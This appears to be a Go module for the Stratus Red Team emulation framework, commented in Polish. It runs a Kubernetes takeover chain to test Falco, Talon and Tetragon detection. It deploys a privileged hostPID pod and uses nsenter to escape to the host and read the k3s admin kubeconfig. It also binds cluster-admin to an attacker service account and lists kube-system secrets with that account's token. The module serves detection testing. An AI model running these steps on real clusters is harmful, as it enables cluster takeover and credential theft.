package kubernetes

import (
	"context"
	_ "embed"
	"fmt"
	"os"
	"time"

	"github.com/aws/smithy-go/ptr"
	"github.com/datadog/stratus-red-team/v2/pkg/stratus"
	"github.com/datadog/stratus-red-team/v2/pkg/stratus/log"
	"github.com/datadog/stratus-red-team/v2/pkg/stratus/mitreattack"
	authnv1 "k8s.io/api/authentication/v1"
	v1 "k8s.io/api/core/v1"
	rbacv1 "k8s.io/api/rbac/v1"
	apierrors "k8s.io/apimachinery/pkg/api/errors"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/client-go/kubernetes"
	"k8s.io/client-go/rest"
	"k8s.io/client-go/tools/clientcmd"
)

//go:embed main.tf
var tf []byte

const techniqueID = "breakout-takeover"

// STRATUS_CHAIN_STEP: deploy (T1610), escape (T1611), bind (T1098),
// exploit (T1098 + pomiar okna), all (domyślnie).
const stepEnvVar = "STRATUS_CHAIN_STEP"

const (
	podName        = "stratus-breakout-takeover"
	crbName        = "stratus-breakout-admin"
	containerImage = "stratus-breakout:local"
	attackerNS     = "attacker-ns"
	attackerSA     = "attacker"
)

func init() {
	stratus.GetRegistry().RegisterAttackTechnique(&stratus.AttackTechnique{
		ID:           techniqueID,
		FriendlyName: "Breakout-takeover chain: deploy privileged container -> escape to host -> cluster-admin binding",
		Platform:     stratus.Kubernetes,
		IsIdempotent: false,
		MitreAttackTactics: []mitreattack.Tactic{
			mitreattack.Execution,
			mitreattack.PrivilegeEscalation,
		},
		Description: `
Łańcuch przejęcia klastra przez ucieczkę z kontenera (obie płaszczyzny detekcji).

T1610 Deploy Container: pod privileged + hostPID tworzony przez API.
T1611 Escape to Host: nsenter -t 1 do przestrzeni nazw hosta i odczyt
  /etc/rancher/k3s/k3s.yaml.
T1098 Account Manipulation: ClusterRoleBinding cluster-admin dla
  ServiceAccounta attacker-ns/attacker.

Krok wybiera zmienna STRATUS_CHAIN_STEP: deploy | escape | bind | exploit | all.
Krok exploit tworzy binding i liczy udane uprzywilejowane żądania,
zanim Talon go usunie.

Warm-up: namespace z etykietą pod-security.kubernetes.io/enforce=privileged.

https://attack.mitre.org/techniques/T1610/
https://attack.mitre.org/techniques/T1611/
https://attack.mitre.org/techniques/T1098/
`,
		Detection: `
T1610: Falco k8s_audit (create pods, privileged) -> Talon kubernetes:terminate.
T1611: setns do przestrzeni nazw PID 1 (Falco, Tetragon Post); exec/openat
  procesu poda w przestrzeni mnt hosta -> Tetragon Override + Sigkill.
T1098: Falco k8s_audit (create clusterrolebindings) -> Talon
  kubernetes:deleteresource z required_role_ref=cluster-admin.
`,
		PrerequisitesTerraformCode: tf,
		Detonate:                   detonate,
		Revert:                     revert,
	})
}

func detonate(params map[string]string, providers stratus.CloudProviders) error {
	client := providers.K8s().GetClient()
	namespace := params["namespace"]
	correlationID := providers.K8s().UniqueCorrelationId.String()
	ctx := context.Background()

	step := resolveStep(os.Getenv(stepEnvVar))
	log.Println("Detonating breakout-takeover chain (step=" + step + ") in namespace " + namespace)

	if step == "exploit" {
		return exploitAndMeasure(client, correlationID)
	}

	if step == "deploy" || step == "escape" || step == "all" {
		podSpec := buildPodSpec(namespace, correlationID, step)
		providers.K8s().ApplyPodConfig(techniqueID, podSpec)

		_, err := client.CoreV1().Pods(namespace).Create(ctx, podSpec, metav1.CreateOptions{})
		if err != nil {
			log.Println("[!] unable to create pod: " + err.Error() + " (kontynuuje)")
		} else {
			log.Println("Pod " + podSpec.Name + " created — T1610 audit signal fired")
		}
	}

	if step == "bind" || step == "all" {
		crb := buildCRB(correlationID)
		_, err := client.RbacV1().ClusterRoleBindings().Create(ctx, crb, metav1.CreateOptions{})
		if err != nil {
			log.Println("[!] unable to create clusterrolebinding: " + err.Error() + " (kontynuuje)")
		} else {
			log.Println("ClusterRoleBinding " + crb.Name + " created — T1098 audit signal fired")
		}
	}

	log.Println("Chain: T1610 deploy container -> T1611 escape to host -> T1098 cluster-admin binding")
	return nil
}

func revert(params map[string]string, providers stratus.CloudProviders) error {
	client := providers.K8s().GetClient()
	namespace := params["namespace"]
	ctx := context.Background()
	grace := metav1.DeleteOptions{GracePeriodSeconds: ptr.Int64(0)}

	log.Println("Reverting breakout-takeover scenario")

	if err := client.CoreV1().Pods(namespace).Delete(ctx, podName, grace); err != nil {
		if !apierrors.IsNotFound(err) {
			log.Println("unable to delete pod: " + err.Error())
		}
	}

	if err := client.RbacV1().ClusterRoleBindings().Delete(ctx, crbName, metav1.DeleteOptions{}); err != nil {
		if !apierrors.IsNotFound(err) {
			log.Println("unable to delete clusterrolebinding: " + err.Error())
		}
	}

	return nil
}

func buildPodSpec(namespace, correlationID, step string) *v1.Pod {
	needsHostPID := step == "escape" || step == "all"

	return &v1.Pod{
		ObjectMeta: metav1.ObjectMeta{
			Name:      podName,
			Namespace: namespace,
			Labels: map[string]string{
				"datadoghq.com/stratus-red-team":                "true",
				"datadoghq.com/stratus-red-team-correlation-id": correlationID,
				"datadoghq.com/stratus-red-team-stage":          "detonation",
			},
		},
		Spec: v1.PodSpec{
			NodeName:      "master",
			HostPID:       needsHostPID,
			RestartPolicy: v1.RestartPolicyNever,
			Containers: []v1.Container{{
				Name:            "alpine",
				Image:           containerImage,
				ImagePullPolicy: v1.PullNever,
				Command:         []string{"sh", "-c"},
				Args:            []string{buildPodScript(step)},
				SecurityContext: &v1.SecurityContext{
					Privileged: ptr.Bool(true),
				},
			}},
		},
	}
}

func buildCRB(correlationID string) *rbacv1.ClusterRoleBinding {
	return &rbacv1.ClusterRoleBinding{
		ObjectMeta: metav1.ObjectMeta{
			Name: crbName,
			Labels: map[string]string{
				"datadoghq.com/stratus-red-team":                "true",
				"datadoghq.com/stratus-red-team-correlation-id": correlationID,
				"datadoghq.com/stratus-red-team-stage":          "detonation",
			},
		},
		RoleRef: rbacv1.RoleRef{
			APIGroup: "rbac.authorization.k8s.io",
			Kind:     "ClusterRole",
			Name:     "cluster-admin",
		},
		Subjects: []rbacv1.Subject{{
			Kind:      "ServiceAccount",
			Name:      attackerSA,
			Namespace: attackerNS,
		}},
	}
}

func resolveStep(raw string) string {
	switch raw {
	case "deploy", "escape", "bind", "exploit", "all":
		return raw
	default:
		return "all"
	}
}

func buildPodScript(step string) string {
	if step == "deploy" {
		return `echo '[*] stratus breakout-takeover step=deploy (T1610 signal)'
echo 'privileged pod running; T1610 audit event already fired on create'
sleep 300`
	}

	return `echo '[*] stratus breakout-takeover chain (T1611 escape to host)'
sleep 3
(
` + escapeSnippet + `
) || echo '[!] escape faza zakonczona bledem (kontynuuje)'
echo '[*] escape chain done'`
}

// nsenter z util-linux (nie busybox), żeby proc.name było "nsenter".
const escapeSnippet = `echo '--- T1611 Escape to Host ---'
nsenter -t 1 -m -u -i -n -p -- cat /etc/rancher/k3s/k3s.yaml 2>&1 || true`

func ensureAttacker(admin kubernetes.Interface) {
	ctx := context.Background()
	_, _ = admin.CoreV1().Namespaces().Create(ctx,
		&v1.Namespace{ObjectMeta: metav1.ObjectMeta{Name: attackerNS}}, metav1.CreateOptions{})
	_, _ = admin.CoreV1().ServiceAccounts(attackerNS).Create(ctx,
		&v1.ServiceAccount{ObjectMeta: metav1.ObjectMeta{Name: attackerSA, Namespace: attackerNS}},
		metav1.CreateOptions{})
}

// attackerClient uwierzytelnia się tokenem SA atakującego, nie certyfikatem admina.
func attackerClient(admin kubernetes.Interface) (kubernetes.Interface, error) {
	base, err := clientcmd.BuildConfigFromFlags("", os.Getenv("HOME")+"/.kube/config")
	if err != nil {
		return nil, err
	}
	tr, err := admin.CoreV1().ServiceAccounts(attackerNS).CreateToken(context.Background(),
		attackerSA,
		&authnv1.TokenRequest{Spec: authnv1.TokenRequestSpec{ExpirationSeconds: ptr.Int64(3600)}},
		metav1.CreateOptions{})
	if err != nil {
		return nil, err
	}
	cfg := rest.CopyConfig(base)
	cfg.CertFile, cfg.KeyFile, cfg.CertData, cfg.KeyData = "", "", nil, nil
	cfg.BearerToken = tr.Status.Token
	cfg.BearerTokenFile = ""
	return kubernetes.NewForConfig(cfg)
}

// exploitAndMeasure tworzy binding i liczy udane żądania, zanim Talon go usunie.
func exploitAndMeasure(admin kubernetes.Interface, correlationID string) error {
	ctx := context.Background()
	ensureAttacker(admin)

	atk, err := attackerClient(admin)
	if err != nil {
		return err
	}

	_, preErr := atk.CoreV1().Secrets("kube-system").List(ctx, metav1.ListOptions{Limit: 1})
	log.Println(fmt.Sprintf("[kontrola] dostep przed bindingiem zablokowany: %v", apierrors.IsForbidden(preErr)))

	crb := buildCRB(correlationID)
	tCreate := time.Now()
	if _, err := admin.RbacV1().ClusterRoleBindings().Create(ctx, crb, metav1.CreateOptions{}); err != nil {
		log.Println("[!] create CRB: " + err.Error())
	}
	log.Println("ClusterRoleBinding " + crbName + " created — T1098, rozpoczynam probe")

	var success int
	var tFirst, tLast time.Time
	deadline := time.Now().Add(10 * time.Second)

loop:
	for time.Now().Before(deadline) {
		_, err := atk.CoreV1().Secrets("kube-system").List(ctx, metav1.ListOptions{Limit: 1})
		now := time.Now()
		switch {
		case err == nil:
			success++
			if tFirst.IsZero() {
				tFirst = now
			}
			tLast = now
		case apierrors.IsForbidden(err):
			if success > 0 {
				log.Println(fmt.Sprintf("binding cofniety — Forbidden po %.1f ms od create", now.Sub(tCreate).Seconds()*1000))
				break loop
			}
		}
	}

	log.Println("=== T1098 wynik eksploatacji ===")
	log.Println(fmt.Sprintf("udane uprzywilejowane operacje (list secrets kube-system): %d", success))
	if success > 0 {
		log.Println(fmt.Sprintf("pierwszy sukces: +%.1f ms po create", tFirst.Sub(tCreate).Seconds()*1000))
		log.Println(fmt.Sprintf("ostatni sukces:  +%.1f ms po create", tLast.Sub(tCreate).Seconds()*1000))
		log.Println(fmt.Sprintf("okno wykorzystania uprawnien: %.1f ms", tLast.Sub(tFirst).Seconds()*1000))
	} else {
		log.Println("atakujacy NIE wykonal zadnej operacji w oknie")
	}

	_ = admin.RbacV1().ClusterRoleBindings().Delete(ctx, crbName, metav1.DeleteOptions{})
	return nil
}
